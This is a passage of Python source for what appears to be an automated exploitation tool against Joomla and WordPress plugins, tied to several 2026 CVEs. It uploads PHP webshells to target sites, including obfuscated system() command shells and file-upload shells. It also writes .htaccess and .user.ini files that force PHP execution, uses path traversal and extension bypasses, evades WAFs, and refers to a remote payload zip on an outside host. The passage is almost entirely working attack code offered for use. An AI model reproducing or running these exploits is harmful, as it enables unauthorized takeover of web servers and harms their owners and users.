    params = {'option': 'com_pagebuilderck', 'task': 'fonts.save', token: '1'}
    data = {'local': '1', 'fontvars': 'regular', 'fontname': 'bb', 'url': f'{_PRCE_CALLBACK}/font.css', token: '1'}
    try:
        save = session.post(index_url, params=params, data=data, headers={'Content-Type': 'application/x-www-form-urlencoded', 'Accept': 'application/json,text/plain,*/*', 'Origin': base, 'Referer': home.url}, timeout=timeout, verify=False)
        if save.status_code == 200:
            upload_success = True
    except Exception:
        pass
    if not upload_success:
        upload_success = _prce_force_upload(base, token, index_url, session, timeout)
    try:
        check = session.get(shell_url, timeout=timeout, verify=False)
    except Exception as e:
        return {'url': base, 'vulnerable': False, 'error': _fmt_req_err(e)}
    body = check.text
    title = _prce_extract_title(body)
    if check.status_code == 200 and _prce_rce_confirmed(body):
        return {'url': base, 'vulnerable': True, 'shell_url': shell_url, 'detail': f'RCE confirmed (title: {title or _PRCE_EXPECTED_TITLE})'}
    if check.status_code == 403 and '<?php' in body:
        return {'url': base, 'vulnerable': True, 'shell_url': shell_url, 'detail': 'RCE confirmed (shell exists despite 403)'}
    if check.status_code == 200 and '<?php' in body:
        cara_a_error = 'file written but PHP not executed'
    elif check.status_code == 404:
        cara_a_error = 'shell not found (patch maybe applied)'
    else:
        cara_a_error = f'not confirmed (HTTP {check.status_code})'
    ajax_shell = _prce_ajax_add_picture(base, token, session, timeout)
    if ajax_shell:
        return {'url': base, 'vulnerable': True, 'shell_url': ajax_shell, 'detail': 'RCE confirmed via browse.ajaxAddPicture (Shinday shell)'}
    return {'url': base, 'vulnerable': False, 'error': cara_a_error}


def _upgraft_rand_str(length=8):
    return ''.join(random.choice(string.ascii_lowercase + string.digits) for _ in range(length))


def _upgraft_build_php_payload():
    marker = _upgraft_rand_str(16)
    php = ('<?php /*' + marker + '*/'
           'echo \'<pre>\'.php_uname()."\\n".'
           '\'<br/><form method="post" enctype="multipart/form-data">'
           '<input type="file" name="__">'
           '<input name="_" type="submit" value="Upload"></form>\';'
           'if($_POST){'
           'if(@copy($_FILES[\'__\'][\'tmp_name\'], $_FILES[\'__\'][\'name\'])){echo \'OK\';}'
           'else{echo \'ER\';}'
           '}?>')
    return php.encode('utf-8'), marker


def _upgraft_unescape_url(url):
    if not url:
        return url
    return url.replace('\\/', '/').replace('\\"', '"').replace("\\'", "'")


def _upgraft_normalize_shell_url(target, upload_path):
    upload_path = _upgraft_unescape_url(upload_path)
    if upload_path.startswith('http://') or upload_path.startswith('https://'):
        return upload_path
    if upload_path.startswith('/'):
        parsed = requests.utils.urlparse(target)
        port = f':{parsed.port}' if parsed.port and parsed.port not in (80, 443) else ''
        return f'{parsed.scheme}://{parsed.hostname}{port}{upload_path}'
    return f'{target}/{upload_path}'


def _upgraft_check_one(target, timeout, opts) -> dict:
    base = target.rstrip('/')
    if not _urlparse(base).scheme:
        base = 'http://' + base
    session = requests.Session()
    session.headers.update({'User-Agent': _UA_NORM})
    filename = _upgraft_rand_str(10) + '.php'
    payload, marker = _upgraft_build_php_payload()
    upload_url = f'{base}/wp-admin/admin-ajax.php'
    files = {'files': (filename, payload, 'application/octet-stream')}
    data = {'action': 'img_upload'}
    try:
        resp = session.post(upload_url, data=data, files=files, timeout=timeout, verify=False, allow_redirects=False)
    except Exception as e:
        return {'url': base, 'vulnerable': False, 'error': _fmt_req_err(e)}
    if resp.status_code != 200:
        return {'url': base, 'vulnerable': False, 'error': f'HTTP {resp.status_code}'}
    try:
        j = resp.json()
    except Exception:
        return {'url': base, 'vulnerable': False, 'error': f'JSON parse error: {resp.text[:200]}'}
    if not isinstance(j, dict):
        return {'url': base, 'vulnerable': False, 'error': 'JSON not object'}
    status = j.get('status')
    data_obj = j.get('data') or {}
    src = data_obj.get('src') if isinstance(data_obj, dict) else None
    if status == 1 and src:
        src = _upgraft_unescape_url(src)
        shell_url = _upgraft_normalize_shell_url(base, src)
        return {'url': base, 'vulnerable': True, 'shell_url': shell_url, 'detail': 'CVE-2026-1555 RCE confirmed', 'rce_output': shell_url[:200]}
    return {'url': base, 'vulnerable': False, 'error': f'Upload failed (status={status}): {resp.text[:200]}'}


_HEL3_USER_AGENTS = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36', 'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15', 'Mozilla/5.0 (X11; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0']
_HEL3_TEMPLATE_PATH = '/templates/shaper_helix3/templateDetails.xml'
_HEL3_AJAX_ENDPOINT = '/index.php?option=com_ajax&plugin=helix3&format=json'
_HEL3_CANARY = 'dce1337'
_HEL3_DEFAULT_SHELL = b'<?php $f="\\x73\\x79\\x73\\x74\\x65\\x6d";$f($_REQUEST["c"]);echo"dce1337";?>'
_HEL3_SHELL_VARIANTS = [b'<?php $f="\\x73\\x79\\x73\\x74\\x65\\x6d";$f($_REQUEST["c"]);echo"dce1337";?>', b'<?php $f=chr(115).chr(121).chr(115).chr(116).chr(101).chr(109);$f($_REQUEST[chr(99)]);echo"dce1337";?>', b'<?php $g=$_REQUEST["c"];$d=base64_decode("c3lzdGVt");$d($g);echo"dce1337";?>', b'<?php $f="\\x70\\x61\\x73\\x73\\x74\\x68\\x72\\x75";$f($_REQUEST["c"]);echo"dce1337";?>']
_HEL3_LAYOUT_DIRS = ['/templates/shaper_helix3/layout/', '/templates/shaper_helix3/presets/', '/plugins/system/helix3/layout/', '/media/plg_system_helix3/layout/']
_HEL3_HTACCESS_PAYLOADS = [b'AddType application/x-httpd-php .json\n<FilesMatch "\\.json$">\nSetHandler application/x-httpd-php\n</FilesMatch>\n', b'php_flag engine on\nForceType application/x-httpd-php\nAddHandler application/x-httpd-php .json\n', b'<FilesMatch "\\.json$">\nSetHandler "proxy:fcgi://127.0.0.1:9000"\n</FilesMatch>\n', b'<FilesMatch "\\.json$">\nSetHandler "proxy:unix:/run/php/php-fpm.sock|fcgi://localhost"\n</FilesMatch>\n<FilesMatch "\\.json$">\nSetHandler "proxy:unix:/var/run/php/php-fpm.sock|fcgi://localhost"\n</FilesMatch>\n<FilesMatch "\\.json$">\nSetHandler "proxy:unix:/run/php/php8.1-fpm.sock|fcgi://localhost"\n</FilesMatch>\n<FilesMatch "\\.json$">\nSetHandler "proxy:unix:/run/php/php8.2-fpm.sock|fcgi://localhost"\n</FilesMatch>\n', b'ForceType application/x-httpd-php\nSetHandler application/x-httpd-php\n']
_HEL3_USER_INI_JSON = b'auto_prepend_file = .htaccess\nengine = on\n'


def _hel3_rand_id(n=10):
    return hashlib.sha256(os.urandom(16)).hexdigest()[:n]


def _hel3_rand_ua():
    return random.choice(_HEL3_USER_AGENTS)


def _hel3_make_session():
    s = requests.Session()
    s.headers.update({'User-Agent': _hel3_rand_ua()})
    s.verify = False
    return s


def _hel3_detect(host, timeout):
    info = {'joomla': False, 'helix3': False, 'version': None, 'scheme': None}
    s = _hel3_make_session()
    for scheme in ('https://', 'http://'):
        base = f'{scheme}{host}'
        try:
            resp = s.get(f'{base}{_HEL3_TEMPLATE_PATH}', timeout=timeout, verify=False)
        except Exception:
            continue
        if resp.status_code == 200 and 'shaper_helix3' in resp.text:
            info['helix3'] = True
            info['joomla'] = True
            info['scheme'] = scheme.rstrip('://')
            m = re.search(r'<version>([\d.]+)</version>', resp.text)
            if m:
                info['version'] = m.group(1)
            break
    if not info['joomla']:
        for scheme in ('https://', 'http://'):
            base = f'{scheme}{host}'
            try:
                resp = s.get(f'{base}/administrator/', timeout=timeout, verify=False)
            except Exception:
                continue
            if resp.status_code == 200 and ('name="username"' in resp.text or 'Joomla' in resp.text):
                info['joomla'] = True
                info['scheme'] = scheme.rstrip('://')
                break
    return info


def _hel3_is_vulnerable_version(version):
    if version is None:
        return True
    try:
        parts = version.split('.')
        major = int(parts[0])
        if major < 3:
            return True
        minor = int(parts[1]) if len(parts) > 1 else 0
        if major == 3 and minor < 1:
            return True
        patch = int(parts[2]) if len(parts) > 2 else 0
        if major == 3 and minor == 1 and patch < 1:
            return True
        return False
    except (ValueError, IndexError):
        return True


def _hel3_probe_ajax(host, scheme, timeout):
    res = {'save': False, 'remove': False, 'import': False}
    s = _hel3_make_session()
    pid = _hel3_rand_id(8)
    base = f'{scheme}://{host}'
    ajax_url = f'{base}{_HEL3_AJAX_ENDPOINT}'
    try:
        resp = s.post(ajax_url, data={'data[action]': 'save', 'data[layoutName]': f'_cve49049_{pid}', 'data[content]': json.dumps({'probe': pid})}, timeout=timeout, verify=False)
    except Exception:
        return res
    waf = resp.status_code in (403, 406, 510) or 'security policy' in resp.text.lower()
    if resp.status_code == 200 and 'success' in resp.text and (not waf):
        res['save'] = True
    if res['save']:
        try:
            s.post(ajax_url, data={'data[action]': 'remove', 'data[layoutName]': f'_cve49049_{pid}.json'}, timeout=timeout, verify=False)
            res['remove'] = True
        except Exception:
            pass
    try:
        resp = s.post(ajax_url, data={'data[action]': 'import', 'data[template_id]': '1', 'data[settings]': '{}'}, timeout=timeout, verify=False)
        if resp.status_code == 200 and 'success' in resp.text:
            res['import'] = True
    except Exception:
        pass
    return res


def _hel3_discover_dirs(host, scheme, timeout):
    dirs = list(_HEL3_LAYOUT_DIRS)
    s = _hel3_make_session()
    base = f'{scheme}://{host}'
    try:
        resp = s.get(f'{base}/', timeout=timeout, verify=False)
    except Exception:
        return dirs
    if resp.status_code != 200:
        return dirs
    found = re.findall(r'/templates/([a-zA-Z0-9_\\-]+)/', resp.text)
    for tpl in found:
        d = f'/templates/{tpl}/layout/'
        if d not in dirs:
            dirs.append(d)
    return dirs


def _hel3_upload_shell(host, scheme, timeout):
    out = {'uploaded': False, 'executed': False, 'shell_url': None, 'written': False}
    s = _hel3_make_session()
    pid = _hel3_rand_id(6)
    canary = _HEL3_CANARY
    layout_dirs = _hel3_discover_dirs(host, scheme, timeout)
    base = f'{scheme}://{host}'
    ajax_url = f'{base}{_HEL3_AJAX_ENDPOINT}'
    shell_payloads = list(_HEL3_SHELL_VARIANTS)
    if _HEL3_DEFAULT_SHELL not in shell_payloads:
        shell_payloads.append(_HEL3_DEFAULT_SHELL)
    trav_variants = [(f'../../../../../../tmp/_dce{pid}', [f'/tmp/_dce{pid}.json', f'/tmp/_dce{pid}', f'/tmp/_dce{pid}.php']), (f'../../../../../../cache/_dce{pid}', [f'/cache/_dce{pid}.json', f'/cache/_dce{pid}', f'/cache/_dce{pid}.php']), (f'../../../../../../images/_dce{pid}', [f'/images/_dce{pid}.json', f'/images/_dce{pid}', f'/images/_dce{pid}.php']), (f'../../../../../../tmp/_dce{pid}.php', [f'/tmp/_dce{pid}.php', f'/tmp/_dce{pid}.php.json']), (f'../../../../../../images/_dce{pid}.php', [f'/images/_dce{pid}.php', f'/images/_dce{pid}.php.json'])]
    variants = [(f'_dce{pid}', [f'_dce{pid}.json']), (f'_dce{pid}.php', [f'_dce{pid}.php', f'_dce{pid}.php.json']), (f'_dce{pid}.phtml', [f'_dce{pid}.phtml', f'_dce{pid}.phtml.json']), (f'_dce{pid}.PHP', [f'_dce{pid}.PHP', f'_dce{pid}.PHP.json'])]

    def _try_save(layout_name, content):
        try:
            r = s.post(ajax_url, data={'data[action]': 'save', 'data[layoutName]': layout_name, 'data[content]': content}, timeout=timeout, verify=False)
        except Exception:
            return None
        if r.status_code in (403, 406, 510) or 'security policy' in r.text.lower() or 'modsec' in r.text.lower():
            return None
        if r.status_code == 200 and 'success' in r.text:
            return r.text
        return None

    def _check(shell_url):
        try:
            chk = s.get(shell_url, timeout=timeout, verify=False)
        except Exception:
            return
        if chk.status_code not in (200, 403):
            return
        if chk.status_code == 200:
            body = chk.text or ''
            is_raw = '<?php' in body or '<?=' in body
            if canary in body and (not is_raw):
                out.update(uploaded=True, executed=True, shell_url=shell_url)
            elif canary in body or '<?php' in body or '<?=' in body:
                if not out['uploaded']:
                    out.update(uploaded=True, executed=False, shell_url=shell_url)
        elif chk.status_code == 403 and (not out['uploaded']):
            out.update(uploaded=True, executed=False, shell_url=shell_url)

    def _verify(layout_name):
        try:
            r = s.post(ajax_url, data={'data[action]': 'save', 'data[layoutName]': 'x', 'data[content]': '{}'}, timeout=timeout, verify=False)
            if r.status_code == 200 and layout_name in r.text:
                return True
        except Exception:
            pass
        return False

    written_confirmed = False
    for ht in _HEL3_HTACCESS_PAYLOADS:
        _try_save('.htaccess', ht.decode())
    _try_save('.user.ini', _HEL3_USER_INI_JSON.decode())
    for shell_payload in shell_payloads:
        if out['executed']:
            break
        php_raw = shell_payload.decode('utf-8', errors='replace') if isinstance(shell_payload, bytes) else shell_payload
        for shell_content in [php_raw, json.dumps({'layout': php_raw})]:
            if out['executed']:
                break
            for layout_name, check_files in variants:
                if out['executed']:
                    break
                if not _try_save(layout_name, shell_content):
                    continue
                if not written_confirmed:
                    if _verify(layout_name.split('/')[-1]):
                        written_confirmed = True
                for ldir in layout_dirs + ['/']:
                    if out['executed']:
                        break
                    for cname in check_files:
                        if out['executed']:
                            break
                        _check(f'{base}{ldir}{cname}')
    for shell_payload in shell_payloads:
        if out['executed']:
            break
        php_raw = shell_payload.decode('utf-8', errors='replace') if isinstance(shell_payload, bytes) else shell_payload
        for trav_content in [php_raw, json.dumps({'layout': php_raw})]:
            if out['executed']:
                break
            for layout_name, check_paths in trav_variants:
                if out['executed']:
                    break
                if not _try_save(layout_name, trav_content):
                    continue
                for cp in check_paths:
                    if out['executed']:
                        break
                    _check(f'{base}{cp}')
    if out['uploaded'] and (not out['executed']):
        time.sleep(1)
        for ldir in layout_dirs:
            for cname in [f'_dce{pid}.json', f'_dce{pid}.php.json', f'_dce{pid}.phtml.json', f'_dce{pid}.PHP.json']:
                if out['executed']:
                    break
                _check(f'{base}{ldir}{cname}')
    if written_confirmed and (not out['uploaded']):
        out.update(uploaded=True, executed=False, shell_url=None, written=True)
    return out


def _hel3_check_one(target, timeout, opts) -> dict:
    base = target.rstrip('/')
    if not _urlparse(base).scheme:
        base = 'https://' + base
    p = _urlparse(base)
    host = p.netloc
    try:
        info = _hel3_detect(host, timeout)
    except Exception as e:
        return {'url': base, 'vulnerable': False, 'error': _fmt_req_err(e)}
    if not info['helix3']:
        return {'url': base, 'vulnerable': False, 'error': 'No Helix3 detected'}
    if not _hel3_is_vulnerable_version(info['version']):
        return {'url': base, 'vulnerable': False, 'error': f"Patched (v{info['version']})"}
    use_scheme = info['scheme'] or p.scheme
    try:
        probes = _hel3_probe_ajax(host, use_scheme, timeout)
    except Exception as e:
        return {'url': base, 'vulnerable': False, 'error': _fmt_req_err(e)}
    if not probes['save']:
        return {'url': base, 'vulnerable': False, 'error': 'AJAX save endpoint blocked'}
    try:
        shell = _hel3_upload_shell(host, use_scheme, timeout)
    except Exception as e:
        return {'url': base, 'vulnerable': False, 'error': _fmt_req_err(e)}
    base2 = f'{use_scheme}://{host}'
    if shell['executed'] and shell['shell_url']:
        return {'url': base2, 'vulnerable': True, 'shell_url': shell['shell_url'], 'detail': 'CVE-2026-49049 Helix3 RCE'}
    if shell['uploaded']:
        return {'url': base2, 'vulnerable': True, 'shell_url': shell.get('shell_url'), 'detail': 'CVE-2026-49049 Helix3 (uploaded, no exec)'}
    if shell.get('written'):
        return {'url': base2, 'vulnerable': True, 'shell_url': None, 'detail': 'CVE-2026-49049 Helix3 (write only)'}
    return {'url': base2, 'vulnerable': False, 'error': 'Save OK but shell not written/found'}


# ── Divi Form Builder (CVE-2026-5524) Unauth RCE ─────────────────────────
_DIVI_UPLOAD_DIR = '/wp-content/uploads/de_fb_uploads/'
_DIVI_AJAX_ENDPOINT = '/wp-admin/admin-ajax.php'
_DIVI_AJAX_ACTION = 'de_fb_image_upload'
_DIVI_NONCE_FIELD = 'fb_nonce'
_DIVI_FILE_FIELD = 'file'
_DIVI_WEBSHELL_DEFAULT = b'<?php $f=base64_decode("c3lzdGVt");$f(base64_decode($_REQUEST["x"]));?>'
_DIVI_BYPASS_EXTS = ['.phtml', '.phar', '.php7', '.php5', '.php4', '.shtml']
_DIVI_TXT_MARKER = 'Caterscam'
_DIVI_FORM_PAGES = ['/', '/contact', '/contact-us', '/get-in-touch', '/support', '/quote', '/free-quote', '/request-a-quote', '/inquiry', '/demo', '/get-demo', '/book-demo', '/about', '/services', '/form', '/contact-form', '/reach-us', '/work-with-us', '/apply', '/register', '/signup', '/booking', '/careers']
_DIVI_NONCE_PATTERNS = [r'de_fb_obj\s*=\s*\{[^}]*"fb_nonce"\s*:\s*"([a-f0-9]{10})"', r"de_fb_obj\s*=\s*\{[^}]*'fb_nonce'\s*:\s*'([a-f0-9]{10})'", r'<input[^>]*name=["\']fb_nonce["\'][^>]*value=["\']([a-f0-9]{10})["\']', r'<input[^>]*value=["\']([a-f0-9]{10})["\'][^>]*name=["\']fb_nonce["\']']
_DIVI_INDICATORS = [r'de_fb_obj\s*=', r'divi-form-builder', r'de_formai_ajax_data', r'de_fb_form', r'et_pb_de_fb']
_DIVI_UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36'

def _divi_rand_str(n=10):
    return ''.join(random.choices(string.ascii_lowercase, k=n))

def _divi_normalize_url(u):
    if not u.startswith(('http://', 'https://')):
        u = 'https://' + u
    return u.rstrip('/')

def _divi_build_proxies(proxy):
    return {'http': proxy, 'https': proxy} if proxy else None

def _divi_is_facebook_login_nonce(html, nonce):
    pat = rf'class=["\'][^"\']*fbl-button[^"\']*["\'][^>]*data-fb_nonce=["\']' + re.escape(nonce)
    if re.search(pat, html, re.I):
        return True
    pat2 = rf'data-fb_nonce=["\']' + re.escape(nonce) + r'["\'][^>]*class=["\'][^"\']*fbl-button'
    return bool(re.search(pat2, html, re.I))

def _divi_get_fresh_nonce(base_url, timeout, proxies):
    headers = {'User-Agent': _DIVI_UA, 'Cache-Control': 'no-cache', 'Pragma': 'no-cache'}
    for page in _DIVI_FORM_PAGES:
        try:
            cache_bust = f'nocache={random.random()}'
            sep = '&' if '?' in page else '?'
            url = base_url + page + sep + cache_bust
            r = requests.get(url, headers=headers, timeout=timeout, verify=False, proxies=proxies, allow_redirects=True)
            if r.status_code != 200:
                continue
            body = r.text.replace('&quot;', '"').replace('&amp;', '&')
            if not any(re.search(ind, body, re.I) for ind in _DIVI_INDICATORS):
                continue
            for pat in _DIVI_NONCE_PATTERNS:
                m = re.search(pat, body, re.I | re.DOTALL)
                if m:
                    nonce = m.group(1)
                    if _divi_is_facebook_login_nonce(body, nonce):
                        continue
                    return nonce, page
        except Exception:
            continue
    return None, None

def _divi_do_upload(base_url, nonce, fname, ext, timeout, proxies, shell_data=None):
    ajax_url = urljoin(base_url, _DIVI_AJAX_ENDPOINT)
    full_name = fname + ext
    bypass_val = ext.lstrip('.')
    headers = {'User-Agent': _DIVI_UA, 'Referer': base_url + '/', 'Origin': base_url}
    shell_payload = shell_data if shell_data else _DIVI_WEBSHELL_DEFAULT
    post_data = {'action': _DIVI_AJAX_ACTION, _DIVI_NONCE_FIELD: nonce, 'acceptFileTypes': bypass_val}
    files = {_DIVI_FILE_FIELD: (full_name, shell_payload, 'image/jpeg')}
    try:
        r = requests.post(ajax_url, headers=headers, data=post_data, files=files, timeout=timeout, verify=False, proxies=proxies)
        if r.status_code == 403 and r.text.strip() == '-1':
            return False, None, {'error': 'nonce_failed'}
        if r.status_code == 400 and r.text.strip() == '0':
            return False, None, {'error': 'no_plugin'}
        if r.status_code not in (200, 201):
            return False, None, None
        try:
            j = r.json()
            file_list = j.get('files', [])
            if file_list and len(file_list) > 0:
                uploaded = file_list[0]
                url = uploaded.get('url', '')
                if url and full_name.split('.')[0] in url:
                    return True, url, j
            if isinstance(file_list, list) and len(file_list) == 0:
                return False, None, None
        except ValueError:
            pass
        if full_name in r.text:
            m = re.search(r'https?://[^\s"\'<>]+?' + re.escape(full_name), r.text)
            url = m.group(0) if m else base_url + _DIVI_UPLOAD_DIR + full_name
            return True, url, None
    except Exception:
        pass
    return False, None, None

def _divi_verify_rce(shell_url, timeout, proxies):
    headers = {'User-Agent': _DIVI_UA}
    marker = 'CHK_' + _divi_rand_str(8)
    cmd_b64 = base64.b64encode(('echo ' + marker).encode()).decode()
    try:
        r = requests.get(shell_url, params={'x': cmd_b64}, headers=headers, timeout=timeout, verify=False, proxies=proxies)
        if r.status_code == 200 and marker in r.text:
            return True
    except Exception:
        pass
    return False

def _divi_verify_shell_alive(shell_url, timeout, proxies, shell_data=None):
    headers = {'User-Agent': _DIVI_UA}
    try:
        r = requests.get(shell_url, headers=headers, timeout=timeout, verify=False, proxies=proxies)
        if r.status_code != 200:
            return False
        ct = r.headers.get('content-type', '').lower()
        body = r.text[:500]
        if '<?php' in body or '<?=' in body:
            return False
        if 'attachment' in r.headers.get('content-disposition', '').lower():
            return False
        if ct.startswith('text/html') or len(body) < len(shell_data or b''):
            return True
        return True
    except Exception:
        return False

def _divi_check_one(target, timeout, opts) -> dict:
    base_url = _divi_normalize_url(target)
    proxies = _divi_build_proxies(opts.get('divi_proxy'))
    custom_shell_data = opts.get('divi_shell_data')
    custom_shell_name = opts.get('divi_shell_name')
    nonce = opts.get('divi_nonce')
    if nonce:
        page = '(supplied)'
    else:
        nonce, page = _divi_get_fresh_nonce(base_url, timeout, proxies)
    if not nonce:
        return {'url': base_url, 'vulnerable': False, 'error': 'No DFB form found'}
    if custom_shell_name and not opts.get('divi_ext'):
        custom_ext = '.' + custom_shell_name.rsplit('.', 1)[-1] if '.' in custom_shell_name else None
        if custom_ext and custom_ext.lower() != '.php':
            exts = [custom_ext] + [e for e in _DIVI_BYPASS_EXTS if e != custom_ext]
        else:
            exts = _DIVI_BYPASS_EXTS
    else:
        exts = [('.' + opts['divi_ext']) if opts.get('divi_ext') else _DIVI_BYPASS_EXTS]
    fname = _divi_rand_str(8)
    shell_url = None
    used_ext = None
    nonce_failed = False
    for ext in exts:
        ok, url, resp = _divi_do_upload(base_url, nonce, fname, ext, timeout, proxies, custom_shell_data)
        if ok:
            shell_url = url
            used_ext = ext
            break
        elif resp and resp.get('error') == 'nonce_failed':
            nonce_failed = True
            break
        elif resp and resp.get('error') == 'no_plugin':
            return {'url': base_url, 'vulnerable': False, 'error': 'Plugin not installed'}
    if nonce_failed:
        return {'url': base_url, 'vulnerable': False, 'error': 'Nonce verification failed (stale nonce)'}
    if not shell_url:
        aggressive = opts.get('divi_aggressive') or opts.get('divi_null_byte')
        if aggressive:
            for nb_ext in ['.php%00.jpg', '.php\x00.jpg', '.phtml%00.txt', '.php.jpg', '.phtml.jpg', '.jpg.php', '.php ', '.php.', '.shtml', '.phar', '.pht', '.php5']:
                nb_fname = _divi_rand_str(6)
                nb_ok, nb_url, _ = _divi_do_upload(base_url, nonce, nb_fname, nb_ext, timeout, proxies, custom_shell_data)
                if nb_ok:
                    shell_url = nb_url
                    used_ext = nb_ext
                    break
    if not shell_url:
        return {'url': base_url, 'vulnerable': False, 'error': 'All extensions rejected'}
    no_verify = opts.get('divi_no_verify', False)
    if no_verify:
        rce = None
    elif custom_shell_data:
        rce = _divi_verify_rce(shell_url, timeout, proxies)
        if not rce:
            rce = _divi_verify_shell_alive(shell_url, timeout, proxies, custom_shell_data)
    else:
        rce = _divi_verify_rce(shell_url, timeout, proxies)
    if rce is False:
        remaining = [e for e in _DIVI_BYPASS_EXTS if e != used_ext]
        for alt_ext in remaining:
            alt_fname = _divi_rand_str(8)
            alt_ok, alt_url, alt_resp = _divi_do_upload(base_url, nonce, alt_fname, alt_ext, timeout, proxies, custom_shell_data)
            if alt_ok:
                alt_rce = _divi_verify_rce(alt_url, timeout, proxies) if not no_verify else None
                if alt_rce or alt_rce is None:
                    shell_url = alt_url
                    used_ext = alt_ext
                    status = 'PWNED' if alt_rce else 'UPLOADED'
                    return {'url': base_url, 'vulnerable': bool(alt_rce), 'shell_url': shell_url, 'ext': used_ext, 'detail': f'CVE-2026-5524 Divi RCE [{status}]'}
        return {'url': base_url, 'vulnerable': False, 'shell_url': shell_url, 'ext': used_ext, 'detail': 'Uploaded but not executable', 'error': 'UPLOAD_NO_EXEC'}
    status = 'PWNED' if rce else 'UPLOADED'
    return {'url': base_url, 'vulnerable': bool(rce), 'shell_url': shell_url, 'ext': used_ext, 'detail': f'CVE-2026-5524 Divi RCE [{status}]'}

# ── Astroid Framework (CVE-2026-21628) Unauth RCE ───────────────────────
_ASTROID_SHELL_PHP = r"""<?php echo 'Devco1<pre>'.php_uname()."\n".'<br/><form method="post" enctype="multipart/form-data"><input type="file" name="__"><input name="_" type="submit" value="Upload"></form>';if($_POST){if(@copy($_FILES['__']['tmp_name'], $_FILES['__']['name'])){echo 'OK';}else{echo 'ER';}}?>"""
_ASTROID_SHELL_BYPASS = (
    "<?='Devco1<pre>'.php_uname().\"\\n\".'<br/>"
    '<form method="post" enctype="multipart/form-data">'
    '<input type="file" name="__">'
    '<input name="_" type="submit" value="Upload">'
    "</form>'?>"
    "<?=(function(){if(!isset($_POST['_']))return '';"
    "$t=$_FILES['__']['tmp_name'];$n=$_FILES['__']['name'];"
    "try{if(@move_uploaded_file($t,$n))return 'OK';}catch(\\Throwable $e){}"
    "try{if(@copy($t,$n))return 'OK';}catch(\\Throwable $e){}"
    "try{if(@file_put_contents($n,@file_get_contents($t)))return 'OK';}catch(\\Throwable $e){}"
    "return 'ER';})()?>")
_ASTROID_MARKER = 'Devco1'
_ASTROID_SHELL_B64 = base64.b64encode(_ASTROID_SHELL_PHP.encode()).decode()
_ASTROID_UPLOAD_DIRS = [
    ('.', None), ('images/..', None), ('media/..', None), ('templates/..', None),
    ('administrator', 'administrator'), ('templates', 'templates'),
    ('media', 'media'), ('plugins', 'plugins'), ('components', 'components'),
    ('', None), ('images', 'images'), ('tmp', 'tmp'), ('cache', 'cache'),
]
_ASTROID_SUBPATHS = ['/', '/joomla/', '/site/', '/blog/', '/cms/', '/web/', '/portal/', '/main/', '/new/', '/old/', '/test/', '/dev/', '/staging/', '/backup/', '/j/', '/home/', '/public/', '/www/', '/en/']
_ASTROID_HEADERS = {
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
    'Accept-Language': 'en-US,en;q=0.9', 'Accept-Encoding': 'gzip, deflate, br',
    'Connection': 'keep-alive', 'Upgrade-Insecure-Requests': '1',
    'Sec-Fetch-Dest': 'document', 'Sec-Fetch-Mode': 'navigate', 'Sec-Fetch-Site': 'none', 'Sec-Fetch-User': '?1',
    'Sec-Ch-Ua': '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
    'Sec-Ch-Ua-Mobile': '?0', 'Sec-Ch-Ua-Platform': '"Windows"',
}
_ASTROID_AJAX_HEADERS = {
    'Accept': 'application/json, text/javascript, */*; q=0.01',
    'X-Requested-With': 'XMLHttpRequest', 'Sec-Fetch-Dest': 'empty',
    'Sec-Fetch-Mode': 'cors', 'Sec-Fetch-Site': 'same-origin',
}
_ASTROID_ZIP_URL = os.environ.get('ASTROID_ZIP_URL', 'http://pastebin.store/template.zip')
_ASTROID_INSTALL_SHELL = 'k8qiruj6mw.php'

def _astroid_rand_str(n=8):
    return ''.join(random.choices(string.ascii_lowercase + string.digits, k=n))

def _astroid_make_session():
    s = requests.Session()
    s.headers.update(_ASTROID_HEADERS)
    s.verify = False
    s.trust_env = False
    a = requests.adapters.HTTPAdapter(pool_connections=10, pool_maxsize=10, max_retries=urllib3.Retry(total=2, backoff_factor=0.3, status_forcelist=[502, 503, 504]))
    s.mount('http://', a)
    s.mount('https://', a)
    return s

def _astroid_ajax_headers(base):
    h = dict(_ASTROID_HEADERS)
    h.update(_ASTROID_AJAX_HEADERS)
    h['Referer'] = f'{base}/administrator/'
    h['Origin'] = base.rstrip('/')
    return h

def _astroid_get_csrf_token(s, base, timeout):
    url = f'{base}/administrator/'
    try:
        r = s.get(url, timeout=timeout, allow_redirects=True)
    except Exception:
        return None
    if r.status_code != 200:
        return None
    for p in [r'name="([a-f0-9]{32})"\s+value="1"', r'value="1"\s+name="([a-f0-9]{32})"', r'<input[^>]+name="([a-f0-9]{32})"[^>]+value="1"[^>]*/?>', r'<input[^>]+value="1"[^>]+name="([a-f0-9]{32})"[^>]*/?>']:
        m = re.search(p, r.text)
        if m:
            return m.group(1)
    return None

def _astroid_media_upload(s, base, token, svg_name, upload_dir, timeout):
    endpoints = [f'{base}/administrator/index.php']
    params = {'option': 'com_ajax', 'astroid': 'media', 'action': 'upload', 'format': 'json'}
    data = {token: '1', 'media': 'images'}
    if upload_dir:
        data['dir'] = upload_dir
    files = {'file': (svg_name, _ASTROID_SHELL_BYPASS.encode(), 'image/svg+xml')}
    for ep in endpoints:
        try:
            r = s.post(ep, params=params, data=data, files=files, headers=_astroid_ajax_headers(base), timeout=timeout)
        except Exception:
            continue
        if r.status_code != 200:
            continue
        try:
            j = r.json()
            if isinstance(j, dict) and j.get('status') == 'error':
                continue
            d = j.get('data', j) if isinstance(j, dict) else {}
            if isinstance(d, str):
                d = {}
            if isinstance(d, dict) and d.get('filename'):
                return {'endpoint': ep, 'filename': d.get('filename', svg_name), 'folder': d.get('folder', '')}
        except ValueError:
            pass
        now = time.gmtime()
        folder = f'{now.tm_year}/{now.tm_mon:02d}/{now.tm_mday:02d}' if not upload_dir else ''
        return {'endpoint': ep, 'filename': svg_name, 'folder': folder}
    return None

def _astroid_media_rename(s, base, token, endpoint, directory, old_name, new_name, timeout):
